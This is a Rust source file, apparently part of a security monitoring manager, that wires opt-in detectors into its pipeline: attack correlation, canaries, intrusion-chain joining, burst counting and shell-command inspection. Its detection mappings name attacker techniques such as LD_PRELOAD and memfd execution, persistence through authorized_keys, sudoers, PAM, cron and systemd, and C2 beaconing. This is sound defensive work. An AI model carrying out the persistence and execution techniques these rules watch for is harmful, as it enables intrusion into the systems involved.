//! Detection the owner turns on: `[detection]` of the site file, all of it off unless set.
//!
//! ```toml
//! [detection]
//! enable_agentic_correlation = true      # spud_detect::agentic, machine-speed behaviour
//! enable_internal_canary_alerts = true   # spud_detect::canary, sg-internal-canary-v1
//! enable_cross_source_chains = true      # spud_detect::chain, the steps of an intrusion
//! enable_ingest_burst_rollup = true      # spud_ingest::rollup, exact counts of a flood
//! enable_shell_ast = true                # spud_detect::shell_ast, multi-stage shell pipeline inspection
//! ```
//!
//! **Off is as before.** With a flag off its detector is not made, nothing is fed to it, and
//! the health record, the settings file and every decision are what they were. With a flag on
//! the rule engines, their rules, their results and their saved state (the checkpoint digest
//! included) still do not change: the detectors stand beside the engine and read what it
//! decided. What they remember is bounded, in memory only and starts cold at a restart, which
//! costs at most the last three minutes of a lead-up (half an hour of a chain's) and may name
//! something once more.
//!
//! **Evidence only.** A finding makes or raises a case and nothing else. The action step
//! decides nothing about a case one of these findings named ([`is_opt_in_code`]), in trial
//! included, and never reads a severity one of them raised ([`is_raised`]); the closing step
//! keeps such a case open (its category is not one it knows).
//!
//! **Agent records** ([`crate::agent_decide`]). A finding is a second opinion on the record
//! that completed it, like the native pack's: with no typed alert it names the case; with one
//! it stands beside it (`native_code`) and raises the case's level when it is higher. A routine
//! binding does not hide a record one of these findings is about. Only here are canary records
//! read: their decoder is given by the manager's own ingest, to a record an enrolled sensor
//! sent.
//!
//! **The alert file** ([`crate::live`]). Its alerts are admitted exactly as before; a
//! correlation finding is a case of its own beside them ([`AlertFile`]), judged at the alerts'
//! own times. It has its own correlator: a machine that reports to both inputs would otherwise
//! have each of its lines counted twice.
//!
//! **Chains** ([`Chains`], agent records only). Each record is named as at most one step, from
//! the typed facts, the native pack and the rule engine, never from text. A step is as sure as
//! its record: verified when the site names the device and the record's own origin flags say so,
//! else only claimed. A finding is a second opinion like any other, so it never outranks one as
//! serious: a change of a trust file stays the native pack's case, and the chain is told in that
//! case's words ([`add_words`]), keeps it from being hidden as routine or closed as announced,
//! and is counted. Two inputs the correlator could use do not exist here and are not made up: an
//! owner's baseline of administrators, so `sg-chain-new-admin-path-v1` is never found, and signed
//! change receipts, so nothing explains a change.
//!
//! **Rollup** ([`Rollup`], agent records only). Counts what was decided and decides nothing: no
//! record, case or finding is folded, held back or dropped because of it. Every record is
//! counted once, after its decision, by the device the gateway authenticated, so a flood shows in
//! health as a few numbers. Critical records and those of a sensor in trouble have lanes of their
//! own there, which a flood cannot use up. What one window held is gone two windows later; the
//! totals and the lanes' counts are since the start.
use crate::{
    agent_native::{self, SensorFinding},
    pipeline,
};
use serde::Deserialize;
use spud_detect::{
    RuleEvent, RuleMatch,
    agentic::{AGENTIC_RULES, AgenticCorrelator, AgenticFinding, ChainStage},
    canary::{CANARY_DESCRIPTION, CANARY_GROUPS, CANARY_RULE, CanaryDetector},
    chain::{CHAIN_RULES, ChainContext, ChainCorrelator, ChainInput, ChainSignal, IdentityConfidence, PersistencePath},
    shell_ast::{self, ShellRiskSeverity},
};
use spud_ingest::rollup::{
    AuthenticatedSource, BurstRollup, EventClass, GroupingDigest, Lane, Limits, Observation, Rollup as Burst,
    RollupReport,
};
use spud_proto::{
    Map, Sha256Hex, Value,
    types::{Timestamp, ids::EventId, severity::Severity},
};
use std::{
    cmp::Reverse,
    collections::{BTreeMap, VecDeque},
};

/// `[detection]` of the site file. Absent, or a flag absent: off.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct DetectionSection {
    /// Correlate machine-speed attack behaviour ([`spud_detect::agentic`]).
    #[serde(default)]
    pub enable_agentic_correlation: bool,
    /// Alert when a planted canary is touched ([`spud_detect::canary`]). Needs cases from agent
    /// records (`[feeds.agents] cases`): canaries are the sensors'.
    #[serde(default)]
    pub enable_internal_canary_alerts: bool,
    /// Join an intrusion's steps on one machine ([`spud_detect::chain`]). Needs cases from agent
    /// records.
    #[serde(default)]
    pub enable_cross_source_chains: bool,
    /// Count floods of agent records without losing one ([`spud_ingest::rollup`]). Needs cases
    /// from agent records.
    #[serde(default)]
    pub enable_ingest_burst_rollup: bool,
    /// Inspect structured shell command pipelines for obfuscated or multi-stage attack patterns
    /// ([`spud_detect::shell_ast`]). Evidence only; off by default.
    #[serde(default)]
    pub enable_shell_ast: bool,
}

pub(crate) const SHELL_AST_CRITICAL_CODE: &str = "sg-shell-ast-critical-v1";
pub(crate) const SHELL_AST_HIGH_CODE: &str = "sg-shell-ast-high-v1";
pub(crate) const SHELL_AST_MEDIUM_CODE: &str = "sg-shell-ast-medium-v1";

const SHELL_AST_CRITICAL: SensorFinding = SensorFinding {
    code: SHELL_AST_CRITICAL_CODE,
    level: 13,
    description: "Obfuscated or multi-stage critical shell command pattern",
    groups: &["process", "shell_ast"],
};
const SHELL_AST_HIGH: SensorFinding = SensorFinding {
    code: SHELL_AST_HIGH_CODE,
    level: 10,
    description: "Obfuscated or multi-stage high-risk shell command pattern",
    groups: &["process", "shell_ast"],
};
const SHELL_AST_MEDIUM: SensorFinding = SensorFinding {
    code: SHELL_AST_MEDIUM_CODE,
    level: 7,
    description: "Suspicious multi-stage shell command pattern",
    groups: &["process", "shell_ast"],
};

pub(crate) const SHELL_AST_RULES: [SensorFinding; 3] = [SHELL_AST_CRITICAL, SHELL_AST_HIGH, SHELL_AST_MEDIUM];

/// `decoder.name` and `location` of a record made for a finding that has none of its own.
pub(crate) const FINDING_DECODER: &str = "spud-agentic";
/// Findings from the alert file waiting for room in the queue, at most.
const MAX_WAITING: usize = 64;
/// Longest plain-words description a case carries (the normaliser's limit).
const MAX_DESCRIPTION_CHARS: usize = 240;
/// Seconds of the manager's clock one window of the rollup covers.
const ROLLUP_WINDOW_SECONDS: u64 = 300;
/// Bursts of a window shown in health: of the two reserved lanes, and of the ordinary one.
const SHOWN_RESERVED: usize = 8;
const SHOWN_ORDINARY: usize = 4;

/// A rule code only this module's detectors give.
pub(crate) fn is_opt_in_code(code: &str) -> bool {
    code == CANARY_RULE
        || AGENTIC_RULES.iter().any(|r| r.code() == code)
        || CHAIN_RULES.iter().any(|r| r.code() == code)
        || SHELL_AST_RULES.iter().any(|r| r.code == code)
}

/// Whether a case's words say one of these findings raised its level
/// ([`agent_native::raise`] puts the finding's fixed words first).
pub(crate) fn is_raised(signature: &str) -> bool {
    signature.starts_with(CANARY_DESCRIPTION)
        || AGENTIC_RULES.iter().any(|r| signature.starts_with(r.label().description))
        || CHAIN_RULES.iter().any(|r| signature.starts_with(r.label().description))
        || SHELL_AST_RULES.iter().any(|r| signature.starts_with(r.description))
}

/// Add a chain's fixed `words` after the words of a case something else named. The case's rule,
/// level, categories and the start of its words stay, so nothing that reads them changes. The
/// chain's own words are never cut: the reviewer knows the case by them
/// ([`crate::opt_in_signals`]).
pub(crate) fn add_words(record: &mut Value, words: &str) {
    let Some(Value::Object(rule)) = record.as_object_mut().and_then(|m| m.get_mut("rule")) else { return };
    let said = rule.get("description").and_then(Value::as_str).unwrap_or_default();
    if said.contains(words) {
        return;
    }
    let room = MAX_DESCRIPTION_CHARS.saturating_sub(words.chars().count().saturating_add(1));
    let start: String = said.chars().take(room).collect();
    rule.insert("description".into(), Value::from(format!("{} {words}", start.trim_end()).trim_start()));
}

/// The finding a decision row recorded, made again for the review export: what its detector
/// remembered then is gone, so its code and level are taken from the row and its words from
/// the code. `None` for a code that is not one of these.
pub(crate) fn recorded(code: &str, level: u8) -> Option<SensorFinding> {
    if code == CANARY_RULE {
        return Some(SensorFinding {
            code: CANARY_RULE,
            level,
            description: CANARY_DESCRIPTION,
            groups: CANARY_GROUPS,
        });
    }
    if let Some(rule) = SHELL_AST_RULES.into_iter().find(|r| r.code == code) {
        return Some(SensorFinding { level, ..rule });
    }
    let agentic = AGENTIC_RULES.into_iter().map(|r| (r.code(), r.label()));
    let chain = CHAIN_RULES.into_iter().map(|r| (r.code(), r.label()));
    agentic.chain(chain).find(|(c, _)| *c == code).map(|(code, label)| SensorFinding {
        code,
        level,
        description: label.description,
        groups: label.groups,
    })
}

/// The record a finding gets when the one that completed it has no shape a case can be made
/// from (a refused privilege request the sensor sent as evidence only).
pub(crate) fn bare_record(agent: Map, manager: &str, observed_ms: i64, event_id: &str) -> Value {
    let mut record = agent_native::unreadable_record(agent, manager, observed_ms, event_id);
    if let Value::Object(map) = &mut record {
        map.insert("location".into(), Value::from(FINDING_DECODER));
        map.insert("decoder".into(), decoder());
    }
    record
}

fn decoder() -> Value {
    Value::Object(crate::object([("name", Value::from(FINDING_DECODER))]))
}

/// The machine a record is about, as the rule engine is given it.
fn asset(record: &Value) -> &str {
    record.get("agent").and_then(|v| v.get("id")).and_then(Value::as_str).unwrap_or("unresolved")
}

/// Findings by code and what could not be judged, since start.
#[derive(Debug, Default)]
struct Tally {
    findings: BTreeMap<&'static str, u64>,
    errors: u64,
}
impl Tally {
    fn note<T>(&mut self, found: Result<T, spud_detect::Error>) -> Option<T> {
        if found.is_err() {
            self.errors = self.errors.saturating_add(1);
        }
        found.ok()
    }
    fn count(&mut self, code: &'static str) {
        let n = self.findings.entry(code).or_default();
        *n = n.saturating_add(1);
    }
}

/// One correlator and its counts.
#[derive(Debug, Default)]
struct Agentic(AgenticCorrelator);
impl Agentic {
    fn observe(
        &mut self,
        tally: &mut Tally,
        record: &Value,
        matched: Option<RuleMatch>,
        event_seconds: u64,
        now: u64,
    ) -> Vec<AgenticFinding> {
        let event = RuleEvent { asset: asset(record), fields: pipeline::rule_fields(record) };
        let found = tally.note(self.0.observe(&event, matched, event_seconds, now)).unwrap_or_default();
        found.iter().for_each(|f| tally.count(f.code));
        found
    }
    fn health(&self) -> serde_json::Value {
        let c = self.0.counters;
        serde_json::json!({
            "sources": self.0.source_len(),
            "machines": self.0.host_len(),
            "state_bytes": self.0.state_bytes(),
            "source_evictions": c.source_evictions,
            "machine_evictions": c.host_evictions,
            "entry_evictions": c.entry_evictions,
            "suppressed_findings": c.suppressed_findings,
        })
    }
}

/// What the stored record says for the chain rules, read before the rule engine holds it.
/// Nothing with the flag off.
#[derive(Clone, Copy, Debug, Default)]
pub(crate) struct Step {
    /// The step the sensor's typed facts name; the rule engine may still name one.
    signal: Option<ChainSignal>,
    verified: bool,
}

#[cfg(test)]
impl Step {
    pub(crate) fn for_test(signal: ChainSignal, verified: bool) -> Self {
        Self { signal: Some(signal), verified }
    }
}

/// The step the native pack's finding for a record names. A file change counts only when the pack
/// judged it one, so never the first read of a place.
fn native_signal(source: &str, data: Option<&Value>, rule: spud_detect::Rule) -> Option<ChainSignal> {
    use spud_detect::Rule;
    if source == "net" {
        return net_conn_signal(data);
    }
    match rule {
        Rule::TrustChange | Rule::AccountChange if source == "fim" => {
            let group = data.and_then(|d| d.get("group")).and_then(Value::as_str)?;
            PersistencePath::from_fim_group(group).map(ChainSignal::Persistence)
        }
        // The audit or journal record of an account being changed.
        Rule::AccountChange => Some(ChainSignal::Persistence(PersistencePath::Shadow)),
        Rule::PrivilegeDenied => Some(ChainSignal::PrivilegeDenied),
        _ => None,
    }
}

/// Map `spud-agent` `net_conn` sensor alerts (`source == "net"`) into [`ChainSignal`] steps:
/// - `net_listener_new` on a non-loopback address opens a new remote entry path (`NewAdminEntry`);
/// - `net_watch_port` / `net_scan_burst` marks active network recon or suspicious egress (`SuspiciousExec`).
pub(crate) fn net_conn_signal(data: Option<&Value>) -> Option<ChainSignal> {
    let data = data?.as_object()?;
    let kind = data.get("kind").or_else(|| data.get("event")).and_then(Value::as_str)?;
    match kind {
        "net_listener_new" => {
            let local_ip = data.get("local_ip").and_then(Value::as_str).unwrap_or_default();
            let is_loopback = local_ip.parse::<std::net::IpAddr>().is_ok_and(|ip| ip.is_loopback());
            (!is_loopback).then_some(ChainSignal::NewAdminEntry)
        }
        "net_watch_port" | "net_scan_burst" => Some(ChainSignal::SuspiciousExec),
        _ => None,
    }
}

/// Map successfully projected `spud-proc-watch` and `spud-persistence-watch` candidate records
/// into [`ChainSignal`] steps when `[detection] enable_cross_source_chains = true`.
/// Called only AFTER `spud_ingest::agent_alert::project` validates the record as a `Candidate`,
/// so malformed (`proc_watch_shape`, `persistence_watch_shape`) or `retain_only` records never
/// contribute a chain step.
pub(crate) fn projected_watch_signal(candidate: &Map) -> Option<ChainSignal> {
    use spud_ingest::agent_alert::typed;
    let decoder = candidate.get("decoder")?.get("name")?.as_str()?;
    let data = candidate.get("data")?.as_object()?;
    match decoder {
        typed::PROC_WATCH_DECODER => match data.get("proc_watch")?.get("kind")?.as_str()? {
            "proc_ld_preload" => Some(ChainSignal::Persistence(PersistencePath::LdSoPreload)),
            "proc_memfd_exec" | "proc_deleted_exe" | "proc_tmp_exec" | "proc_kernel_module_new" => {
                Some(ChainSignal::SuspiciousExec)
            }
            _ => None,
        },
        typed::PERSISTENCE_WATCH_DECODER => match data.get("persistence_watch")?.get("category")?.as_str()? {
            "systemd_generator" | "systemd_unit" => Some(ChainSignal::Persistence(PersistencePath::SystemdUnit)),
            "authorized_keys" => Some(ChainSignal::Persistence(PersistencePath::AuthorizedKeys)),
            "cron" => Some(ChainSignal::Persistence(PersistencePath::Cron)),
            "sudoers" => Some(ChainSignal::Persistence(PersistencePath::Sudoers)),
            "pam" => Some(ChainSignal::Persistence(PersistencePath::Pam)),
            "ssh_config" => Some(ChainSignal::Persistence(PersistencePath::SshConfig)),
            _ => None,
        },
        _ => None,
    }
}

/// Map `spud-flowd` alert types (`defense_flow_type`) into [`ChainSignal`] steps for cross-source
/// correlation alongside endpoint signals.
pub fn flow_alert_signal(kind: &str) -> Option<ChainSignal> {
    match kind {
        "new_admin_path" | "untrusted_admin_attempt" => Some(ChainSignal::NewAdminEntry),
        "vertical_scan" | "horizontal_scan" | "threat_intel_contact" | "c2_beaconing" => {
            Some(ChainSignal::SuspiciousExec)
        }
        _ => None,
    }
}

/// The step a typed rule names. A failed login is none, however many: the Internet supplies them
/// all day. Non-routine `sudo` / `su` (`5402` / `5303`) maps to [`ChainSignal::PrivilegeTool`],
/// which participates only in `sg-chain-new-admin-path-v1` alongside a new admin entry + persistence.
fn typed_signal(id: u32) -> Option<ChainSignal> {
    Some(match id {
        // A login that worked after failures, or of an account that should stay unused; audit's
        // own anomalies of who logged in, from where, how often and when.
        40101 | 40112 | 80722 | 80724..=80726 => ChainSignal::AuthAnomaly,
        // Non-routine privilege tool invocation (feeds only NewAdminPath when paired with entry + persistence).
        5303 | 5402 => ChainSignal::PrivilegeTool,
        // Audit's anomaly of a switch to root.
        80721 => ChainSignal::PrivilegeEscalation,
        // The refusals `spud_detect::agentic` counts.
        5302 | 5404..=5406 | 100767 => ChainSignal::PrivilegeDenied,
        // The web server's account ran a shell.
        100742 => ChainSignal::ServiceToShell,
        // Shells with no session and no terminal, and audit's anomaly of a program.
        100743 | 100744 | 80712 => ChainSignal::SuspiciousExec,
        // A service file was added or changed.
        100766 => ChainSignal::Persistence(PersistencePath::SystemdUnit),
        _ => return None,
    })
}

/// The chain correlator. See the module documentation.
#[derive(Debug, Default)]
struct Chains(ChainCorrelator);
impl Chains {
    /// The most serious of what the record completed, and of several the rule named first.
    fn observe(
        &mut self,
        tally: &mut Tally,
        asset: &str,
        record: i64,
        (signal, verified): (ChainSignal, bool),
        (event_seconds, now): (u64, u64),
    ) -> Option<SensorFinding> {
        // The record's number in the evidence store: the sensor's own id is too long.
        let evidence_id = format!("record-{record}");
        let input = ChainInput {
            evidence_id: &evidence_id,
            signal,
            identity: if verified { IdentityConfidence::Verified } else { IdentityConfidence::ClaimedOnly },
            context: ChainContext::Unexplained,
            object: None,
        };
        let found = tally.note(self.0.observe(asset, &input, event_seconds, now))?;
        found.iter().for_each(|f| tally.count(f.code));
        let found = found.into_iter().max_by_key(|f| (f.level, Reverse(f.rule)))?;
        recorded(found.code, agent_native::level(found.level))
    }
    fn health(&self) -> serde_json::Value {
        let c = self.0.counters;
        serde_json::json!({
            "machines": self.0.machine_len(),
            "state_bytes": self.0.state_bytes(),
            "cooled_down": c.cooled_down,
            "rate_limited": c.rate_limited,
            "link_evictions": c.link_evictions,
            "machine_evictions": c.machine_evictions,
            "machines_refused": c.machines_refused,
            "cooldown_evictions": c.cooldown_evictions,
        })
    }
}

/// One decided record, as the rollup counts it.
#[derive(Debug)]
pub(crate) struct Counted<'a> {
    /// The gateway's device id.
    pub device: &'a str,
    /// The stored record's source; empty when it could not be read.
    pub source: &'a str,
    pub event_id: Option<&'a str>,
    /// Of the stored bytes: the evidence of a record with no usable id.
    pub digest: &'a str,
    pub observed_ms: i64,
    pub received_ms: i64,
    pub rule: Option<(u32, u8)>,
    pub native: Option<(&'a str, u8)>,
    pub code: Option<&'a str>,
    /// Recorded loss, or text the sensor cut or left out.
    pub trouble: bool,
}
impl Counted<'_> {
    /// The higher of what the typed rule and the second opinion say.
    fn severity(&self) -> Severity {
        let level = self.rule.map_or(0, |r| r.1).max(self.native.map_or(0, |n| n.1));
        Severity::from_wazuh_level(i64::from(level)).unwrap_or(Severity::Critical)
    }
    /// A sensor's own reports, and what could not be read, are integrity; else what the rule's
    /// label says; else what the source is for.
    fn class(&self) -> EventClass {
        let groups = self.rule.and_then(|r| spud_detect::rule_label(r.0)).map_or(&[][..], |l| l.groups);
        if self.trouble
            || matches!(self.source, "" | "health" | "gap" | "quarantine" | "blackbox")
            || groups.contains(&"sensor_health")
        {
            return EventClass::Integrity;
        }
        let of_group = |group: &&str| match *group {
            "login" | "login_failure" | "session" => Some(EventClass::Authentication),
            "sudo" => Some(EventClass::Privilege),
            "account" | "file_change" => Some(EventClass::Persistence),
            "process" => Some(EventClass::Execution),
            "network" | "web" => Some(EventClass::Network),
            _ => None,
        };
        groups.iter().find_map(of_group).unwrap_or(match self.source {
            "fim" => EventClass::Persistence,
            "audit" => EventClass::Execution,
            "net" => EventClass::Network,
            "inventory" | "policy" => EventClass::Posture,
            _ => EventClass::Other,
        })
    }
    /// `None` when neither the device nor the evidence has a digest, which nothing stored has.
    fn observation(&self) -> Option<Observation> {
        let source = AuthenticatedSource::from_device_digest(&Sha256Hex::parse(self.device).ok()?);
        let evidence = match self.event_id.and_then(|id| EventId::parse(id).ok()) {
            Some(id) => id,
            None => EventId::from_digest(&Sha256Hex::parse(self.digest).ok()?),
        };
        let rule = self.rule.map(|r| r.0.to_string());
        let grouping = GroupingDigest::of(&[Some(self.source), rule.as_deref(), self.native.map(|n| n.0), self.code]);
        // A record that could not be read has no time of its own.
        let observed = (!self.source.is_empty()).then_some(self.observed_ms);
        Observation::new(source, self.class(), self.severity(), grouping, &evidence, observed, self.received_ms).ok()
    }
}

/// The rollup, the window it is in and what the window before it held.
#[derive(Debug)]
struct Rollup {
    bursts: BurstRollup,
    /// Start of the current window, the manager's clock. `None` until the first record.
    since: Option<u64>,
    before: Option<serde_json::Value>,
    /// Records of each lane since start, whether or not one had a rollup of its own.
    lanes: BTreeMap<Lane, u64>,
}
impl Rollup {
    /// `roster`: the devices the site names, which have their places from the start.
    fn new<'a>(roster: impl Iterator<Item = &'a str>) -> Option<Self> {
        let mut bursts = BurstRollup::new(Limits::default(), []).ok()?;
        for device in roster.filter_map(|d| Sha256Hex::parse(d).ok()) {
            // Past the last place its records are counted as not on the roster.
            let _ = bursts.enroll(AuthenticatedSource::from_device_digest(&device));
        }
        Some(Self { bursts, since: None, before: None, lanes: BTreeMap::new() })
    }

    fn note(&mut self, tally: &mut Tally, record: &Counted<'_>, now: u64) {
        let since = *self.since.get_or_insert(now);
        // The manager's clock may go back; the window then starts again there.
        if now.abs_diff(since) >= ROLLUP_WINDOW_SECONDS {
            self.before = Some(window(&self.bursts.close_window()));
            self.since = Some(now);
        }
        let Some(seen) = record.observation() else {
            tally.errors = tally.errors.saturating_add(1);
            return;
        };
        // The gateway authenticated every device whose record is stored, named by the site or not.
        if let Ok(device) = Sha256Hex::parse(record.device) {
            let _ = self.bursts.enroll(AuthenticatedSource::from_device_digest(&device));
        }
        self.bursts.observe(&seen);
        let n = self.lanes.entry(Lane::of(record.class(), record.severity())).or_default();
        *n = n.saturating_add(1);
    }

    fn health(&self) -> serde_json::Value {
        let report = self.bursts.report();
        let lane = |lane| self.lanes.get(&lane).copied().unwrap_or(0);
        serde_json::json!({
            "totals": report.totals,
            "complete": report.complete,
            "loss_codes": report.loss_codes,
            "lanes": {
                "critical": lane(Lane::Critical),
                "integrity": lane(Lane::Integrity),
                "ordinary": lane(Lane::Ordinary),
            },
            "window_seconds": ROLLUP_WINDOW_SECONDS,
            "window": window(&report),
            "window_before": self.before,
        })
    }
}

/// One window as health shows it: the largest bursts, those of the reserved lanes first and with
/// places of their own.
fn window(report: &RollupReport) -> serde_json::Value {
    let shown = |reserved: bool, most: usize| {
        let mut bursts: Vec<&Burst> = report.rollups.iter().filter(|r| r.lane.is_reserved() == reserved).collect();
        bursts.sort_by_key(|r| (Reverse(r.severity), Reverse(r.summary.total_count)));
        bursts.truncate(most);
        bursts
    };
    let one = |r: &Burst| {
        serde_json::json!({
            "lane": r.lane,
            "class": r.event_class,
            "severity": r.severity,
            "count": r.summary.total_count,
            "first_seen_at": r.summary.first_seen_at,
            "last_seen_at": r.summary.last_seen_at,
            "first_event_id": r.summary.sample_evidence_ids.first(),
        })
    };
    let mut bursts = shown(true, SHOWN_RESERVED);
    bursts.extend(shown(false, SHOWN_ORDINARY));
    serde_json::json!({
        "number": report.window,
        "bursts": report.rollups.len(),
        "overflow": report.overflow.len(),
        "largest": bursts.into_iter().map(one).collect::<Vec<_>>(),
    })
}

/// The detectors that stand beside the agent records' rule engine. Made only when a flag is on.
#[derive(Debug, Default)]
pub(crate) struct AgentRecords {
    agentic: Option<Agentic>,
    canary: Option<CanaryDetector>,
    chains: Option<Chains>,
    rollup: Option<Rollup>,
    shell_ast: bool,
    shell_ast_inspected: u64,
    tally: Tally,
}
impl AgentRecords {
    /// `None`, and nothing allocated, with every flag off. `devices`: those the site names.
    pub(crate) fn open<'a>(section: DetectionSection, devices: impl Iterator<Item = &'a str>) -> Option<Box<Self>> {
        if section == DetectionSection::default() {
            return None;
        }
        Some(Box::new(Self {
            agentic: section.enable_agentic_correlation.then(Agentic::default),
            canary: section.enable_internal_canary_alerts.then(CanaryDetector::new),
            chains: section.enable_cross_source_chains.then(Chains::default),
            rollup: if section.enable_ingest_burst_rollup { Rollup::new(devices) } else { None },
            shell_ast: section.enable_shell_ast,
            shell_ast_inspected: 0,
            tally: Tally::default(),
        }))
    }

    /// What a stored record says for the chain rules. `native` is the native pack's finding for
    /// it, `named` whether the site names its device.
    pub(crate) fn step(
        &self,
        record: &spud_wire::msg::EventRecord,
        native: Option<spud_detect::Rule>,
        named: bool,
    ) -> Step {
        if self.chains.is_none() {
            return Step::default();
        }
        let data = record.body.get("data");
        let signal = if record.source == "net" {
            net_conn_signal(data)
        } else {
            native.and_then(|rule| native_signal(&record.source, data, rule))
        };
        Step { signal, verified: named && data.is_some_and(|d| agent_native::origin_flags_verified(&record.source, d)) }
    }

    /// Enrich `step` with a signal from a successfully projected watch candidate (`spud-proc-watch`
    /// or `spud-persistence-watch`). Never called for evidence-only or rejected records.
    pub(crate) fn with_projected_step(&self, mut step: Step, candidate: &Map) -> Step {
        if self.chains.is_some() && step.signal.is_none() {
            step.signal = projected_watch_signal(candidate);
        }
        step
    }

    /// One record as a step of a chain: one the engine decided, with its result, or one that
    /// never reached it.
    pub(crate) fn chain(
        &mut self,
        asset: &str,
        record: i64,
        step: Step,
        matched: Option<RuleMatch>,
        (event_seconds, now): (u64, u64),
    ) -> Option<SensorFinding> {
        let chains = self.chains.as_mut()?;
        let signal = step.signal.or_else(|| matched.and_then(|m| typed_signal(m.id)))?;
        chains.observe(&mut self.tally, asset, record, (signal, step.verified), (event_seconds, now))
    }

    /// One record decided, whatever of it was decided. Counted and nothing else.
    pub(crate) fn count(&mut self, record: &Counted<'_>, now: u64) {
        if let Some(rollup) = &mut self.rollup {
            rollup.note(&mut self.tally, record, now);
        }
    }

    /// One record the engine decided: the engine's own result and event time.
    pub(crate) fn decided(
        &mut self,
        record: &Value,
        matched: Option<RuleMatch>,
        event_seconds: u64,
        now: u64,
    ) -> Option<SensorFinding> {
        let found = self.agentic.as_mut()?.observe(&mut self.tally, record, matched, event_seconds, now);
        worst(found)
    }

    /// One refused privilege request the native pack found.
    pub(crate) fn privilege_denied(&mut self, asset: &str, event_seconds: u64, now: u64) -> Option<SensorFinding> {
        let found = self.agentic.as_mut()?.0.observe_privilege_denied(asset, event_seconds, now);
        let found = self.tally.note(found)?;
        found.iter().for_each(|f| self.tally.count(f.code));
        worst(found)
    }

    /// One projected record: a canary that was touched.
    pub(crate) fn canary(
        &mut self,
        asset: &str,
        record: &Value,
        event_seconds: u64,
        now: u64,
    ) -> Option<SensorFinding> {
        let found = self.canary.as_mut()?.observe(asset, record, event_seconds, now);
        let found = self.tally.note(found)??;
        self.tally.count(found.code);
        recorded(found.code, agent_native::level(found.level))
    }

    /// One projected record: structured shell command pipeline inspection (opt-in, evidence only).
    /// Inspects only vetted projected command fields (`data.command` from `sudo` and
    /// `data.audit.execve` emitted by `spud-ingest` only when `args_complete && redacted == 0 &&
    /// truncated_args == 0 && !inline_code`) — never arbitrary `full_log` text or raw unvetted
    /// endpoint `argv` objects.
    pub(crate) fn shell_ast(&mut self, record: &Value) -> Option<SensorFinding> {
        if !self.shell_ast {
            return None;
        }
        let command = extract_shell_command(record)?;
        self.shell_ast_inspected = self.shell_ast_inspected.saturating_add(1);
        let analysis = shell_ast::analyze_shell_command(&command);
        let worst = analysis.findings.iter().map(|f| f.severity).max()?;
        let rule = match worst {
            ShellRiskSeverity::Critical => SHELL_AST_CRITICAL,
            ShellRiskSeverity::High => SHELL_AST_HIGH,
            ShellRiskSeverity::Medium => SHELL_AST_MEDIUM,
        };
        self.tally.count(rule.code);
        Some(rule)
    }

    /// Feed a newly admitted `spud-flow-alert-v1` signal (`new_admin_path`, `c2_beaconing`, etc.)
    /// into the cross-source intrusion chain correlator for the matching site machine (`asset`).
    /// Marked unverified (`verified = false`) because flow IP claims are not agent-authenticated.
    pub(crate) fn observe_flow_alert(
        &mut self,
        asset: &str,
        flow_type: &str,
        record_seq: i64,
        event_seconds: u64,
        now: u64,
    ) -> Option<SensorFinding> {
        let signal = flow_alert_signal(flow_type)?;
        let chains = self.chains.as_mut()?;
        chains.observe(&mut self.tally, asset, record_seq, (signal, false), (event_seconds, now))
    }

    pub(crate) fn chains_enabled(&self) -> bool {
        self.chains.is_some()
    }

    pub(crate) fn health(&self) -> serde_json::Value {
        let mut out = serde_json::json!({"findings": self.tally.findings, "errors": self.tally.errors});
        if let Some(map) = out.as_object_mut() {
            if let Some(agentic) = &self.agentic {
                map.insert("agentic".into(), agentic.health());
            }
            if let Some(canary) = &self.canary {
                let c = canary.counters;
                map.insert(
                    "canary".into(),
                    serde_json::json!({"tracked": canary.tracked(), "cooled_down": c.cooled_down, "rate_limited": c.rate_limited, "evictions": c.evictions}),
                );
            }
            if let Some(chains) = &self.chains {
                map.insert("chains".into(), chains.health());
            }
            if let Some(rollup) = &self.rollup {
                map.insert("rollup".into(), rollup.health());
            }
            if self.shell_ast {
                map.insert("shell_ast".into(), serde_json::json!({"inspected": self.shell_ast_inspected}));
            }
        }
        out
    }
}

fn clamp_utf8_bytes(s: &str, max_bytes: usize) -> &str {
    if s.len() <= max_bytes {
        return s;
    }
    let mut end = 0;
    for (idx, ch) in s.char_indices() {
        let next = idx + ch.len_utf8();
        if next > max_bytes {
            break;
        }
        end = next;
    }
    s.get(..end).unwrap_or_default()
}

fn shell_quote_arg(arg: &str) -> String {
    if !arg.is_empty()
        && arg
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'/' | b'-' | b'_' | b'.' | b':' | b'=' | b'+' | b','))
    {
        return arg.to_owned();
    }
    let mut out = String::with_capacity(arg.len() + 2);
    out.push('\'');
    for ch in arg.chars() {
        if ch == '\'' {
            out.push_str("'\\''");
        } else {
            out.push(ch);
        }
    }
    out.push('\'');
    out
}

fn extract_shell_command(record: &Value) -> Option<String> {
    let data = record.get("data")?;
    if let Some(s) = data.get("command").and_then(Value::as_str).filter(|s| !s.trim().is_empty()) {
        return Some(clamp_utf8_bytes(s, shell_ast::MAX_COMMAND_BYTES).to_owned());
    }
    if let Some(execve) = data.get("audit").and_then(|a| a.get("execve")).and_then(Value::as_object) {
        let mut joined = String::new();
        for i in 0..shell_ast::MAX_ARGS_PER_STAGE {
            let key = format!("a{i}");
            let Some(arg) = execve.get(&key).and_then(Value::as_str) else { break };
            if !joined.is_empty() {
                joined.push(' ');
            }
            joined.push_str(&shell_quote_arg(arg));
            if joined.len() >= shell_ast::MAX_COMMAND_BYTES {
                break;
            }
        }
        if !joined.is_empty() {
            return Some(clamp_utf8_bytes(&joined, shell_ast::MAX_COMMAND_BYTES).to_owned());
        }
    }
    None
}

/// The most serious of what one record completed (the credential chain on a tie). The others
/// are counted; the case is the same one.
fn worst(found: Vec<AgenticFinding>) -> Option<SensorFinding> {
    let worst = found.into_iter().max_by_key(|f| (f.level, f.rule))?;
    Some(SensorFinding {
        code: worst.code,
        level: agent_native::level(worst.level),
        description: worst.description,
        groups: worst.groups,
    })
}

/// The correlator beside the alert file's rule engine, and the cases its findings ask for.
#[derive(Debug, Default)]
pub(crate) struct AlertFile {
    agentic: Agentic,
    tally: Tally,
    /// Case records not stored yet. In memory only: a restart loses them, the alerts they are
    /// about are stored either way.
    waiting: VecDeque<Value>,
    dropped: u64,
    admitted: u64,
    refused: u64,
}
impl AlertFile {
    /// `None`, and nothing allocated, with the flag off.
    pub(crate) fn open(section: DetectionSection) -> Option<Box<Self>> {
        section.enable_agentic_correlation.then(Box::default)
    }

